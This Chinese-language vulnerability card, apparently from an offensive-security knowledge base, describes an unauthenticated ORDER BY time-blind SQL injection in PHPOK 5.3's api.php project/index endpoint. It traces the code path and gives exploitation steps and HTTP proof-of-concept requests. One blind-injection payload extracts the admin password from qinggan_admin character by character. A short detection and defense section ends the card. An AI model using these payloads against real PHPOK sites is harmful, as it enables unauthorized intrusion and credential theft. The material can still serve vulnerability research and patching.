---
id: web-php-framework-phpok53-front-sort-orderby-time-blind-sqli
title: PHPOK 5.3 前台 sort 参数直达 ORDER BY：api.php project/index 无认证时间盲注，sleep 按结果行数放大
type: scenario
domain: web
path: web/php/framework
technique: phpok-front-sort-orderby-injection
tags:
- php
- phpok
- cms
- sqli
- orderby
- time-blind
- unauth
- front-end
cve: []
severity: high
confidence: high
affected_versions: PHPOK 5.3
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1240
  verified_at: '2026-12-14T09:59:01+08:00'
  notes: 已对照原文与 3 张图核对：入口 api.php?c=project&f=index（_f 后缀可直接路由）→ load_module 取 sort 置 dt.orderby → phpok('_arclist') → _arclist 取 orderby → list.php arc_all 拼接 ORDER BY 后 get_all，调用链与图 03 调试栈一致；PoC sort=(sleep(5)) 与图 02（sleep(4) 37,048 字节/24,072ms）及图 01（7 行 sleep(3) 21.024s）的按行数放大特性一致；affected_versions 按原文标题『5.3 最新版』设为 PHPOK 5.3；未验证点：原文为本地复现，未对公网实例复测，token 任意值可用的结论取自原文 PoC。
url: /docs/web/php/framework/web-php-framework-phpok53-front-sort-orderby-time-blind-sqli/
draft: false
kb_aliases:
- PHPOK 前台注入
- phpok sort orderby 注入
- project_control load_module 注入
- ORDER BY 时间盲注
- sleep 按行数放大
- phpok api.php 注入
---

## 一句话结论

PHPOK 5.3 前台 `api.php?c=project&f=index` 接口把 `sort` GET 参数原样经 `load_module → _arclist → arc_all` 传进 SQL 的 `ORDER BY` 子句，无认证即可注入；由于 ORDER BY 表达式按结果行逐行求值，`sort=(sleep(N))` 的时间盲注延时是 N 秒乘以返回行数，可作为可靠的注入验证与数据提取 oracle。

## 原理

- **入口约定**：控制器中以下划线 `_f` 结尾的函数可直接被路由调用；`api.php?c=project&f=index&id=news` 进入 `framework/api/project_control.php#index_f()`，当 `$project["module"]` 存在时调用 `load_module($project,$parent_rs)`。
- **参数收集**：`load_module()` 中 `$sort = $this->get('sort')` 取自请求，随后 `if($sort){ $dt['orderby'] = $sort; ... }`，并通过 `$this->call->phpok('_arclist',$dt)` 动态调用到 `framework/phpok_call.php#_arclist()`。
- **传递**：`_arclist()` 里 `$orderby = $rs['orderby'] ? $rs['orderby'] : $project['orderby']`，再把 `$orderby` 作为第 6 个参数传给 `model('list')->arc_all(...)`。
- **sink**：`framework/model/list.php#arc_all()` 直接拼接 `$sql .= " ORDER BY ".$orderby." ";` 后交给 `$this->db->get_all($sql,'id')`，全程无引号包裹、无白名单/类型校验，构成表达式注入（不仅是列名注入）。
- **为什么按行数放大**：`ORDER BY <expr>` 在排序时对每行计算一次表达式；`sort=(sleep(3))` 对 N 行结果执行 N 次 sleep(3)，总延时约为 3×N 秒（实测 7 行约 21 秒；6 行结果 sleep(4) 约 24 秒），这也解释了为什么延时看起来成倍增加。
- **利用面**：ORDER BY 位置可放任意标量表达式，因此可用 `sleep()` 做时间盲注、用 `if(...)`/子查询构造布尔或报错 oracle，从 information_schema 等逐字符提取数据；无需引号即可闭合（参数直接拼在表达式位置）。

## 触发条件

- 目标为 PHPOK 5.3（原文发布时最新版），前台 `api.php` 可达，`project` 控制器的 `index_f` 可被 `f=index` 调用。
- 请求的 `id` 对应已配置 module 的项目（如 news），使 `load_module` 被调用并进入 `arc_all`。
- 目标为 MySQL/MariaDB（`sleep()`、子查询、information_schema 可用），且 `sort` 未被 WAF 拦截。
- 无需登录；`token` 参数可传任意值（示例 `token=1234`）。

## 利用步骤

1. 探测入口：请求 `/api.php?c=project&f=index&token=1234&id=news`，确认返回该项目的列表 JSON。
2. 验证注入：`sort=(sleep(5))`，观察响应耗时约为 5×结果行数；用 `sort=(sleep(4))` 在 6 行数据上得到约 24 秒延时（原文实测）。
3. 估算行数或直接构造盲注：把 `sort` 换成 `if((<条件>),sleep(3),0)` 之类的表达式，按是否出现 3×N 秒延时判断条件真假。
4. 逐字符提取：在条件中嵌套子查询（如 `(select ascii(substr(user(),1,1)))>N`），以延时作为 oracle 枚举库名/表名/管理员口令。
5. 或使用报错型表达式（`extractvalue`/`updatexml`）在 ORDER BY 位置直接回显错误信息，加速取数。

## PoC

```http
GET /api.php?c=project&f=index&token=1234&id=news&sort=(sleep(5)) HTTP/1.1
Host: target
```

- 返回体为正常列表 JSON，但耗时约 5 秒 × 行数；原文在 6 行数据上用 `sort=(sleep(4))` 得到约 24 秒（37,048 字节响应 / 24,072 ms）。
- 本地 SQL 验证按行求值：`select * from qinggan_user_ext order by sleep(3)` 对 7 行数据耗时 21.024 秒。

盲注表达式示例（按目标实际表结构调整）：

```http
GET /api.php?c=project&f=index&token=1234&id=news&sort=(if((select ascii(substr((select password from qinggan_admin limit 1),1,1)))>100,sleep(3),0)) HTTP/1.1
```

## 变体与关联

- 变体：`sort` 值也会写进分页 URL（`&sort=` 原样回显），可辅助确认参数被解析；`orderby` 同样可能来自项目配置，若后台可改项目排序字段也可形成二次注入。
- 关联 [[web-php-framework-joomla-com-fields-fullordering-unauth-sqli]]：同为前台参数直达 ORDER BY 的未授权注入（Joomla `list[fullordering]`），但 Joomla 案例走报错注入，本卡利用 sleep 按行数放大的时间盲注。
- 关联 [[web-php-deserialization-phpok-api-code-csrf-token-forgery-cache-destruct-webshell]]：同产品其他漏洞（API code 伪造 CSRF token 到缓存销毁/写 webshell），可组合评估。
- 变体：凡把用户输入直接拼进 `ORDER BY` 的列表接口（不限于 PHPOK）都适用同一套时间/布尔/报错 oracle 思路。

## 检测与防御

- 检测：请求参数中出现 `sleep(`、`if(`、子查询等出现在 `sort`/`orderby` 类参数中；响应耗时与结果行数成比例异常增长；SQL 日志中 `ORDER BY` 后跟随函数调用。
- 防御：ORDER BY 不允许拼接用户输入，只接受映射表中的列名/方向（白名单），或强制 `intval`/枚举；使用参数化无法覆盖 ORDER BY 时必须在应用层做白名单校验；对 `api.php` 前台接口做鉴权与速率限制；升级到修复版本。
- 审计：搜索 `"ORDER BY ".$` 形式的拼接，回溯参数来源是否经过 `get()` 等直接取请求值的路径；关注控制器 `_f` 后缀函数的可达性。
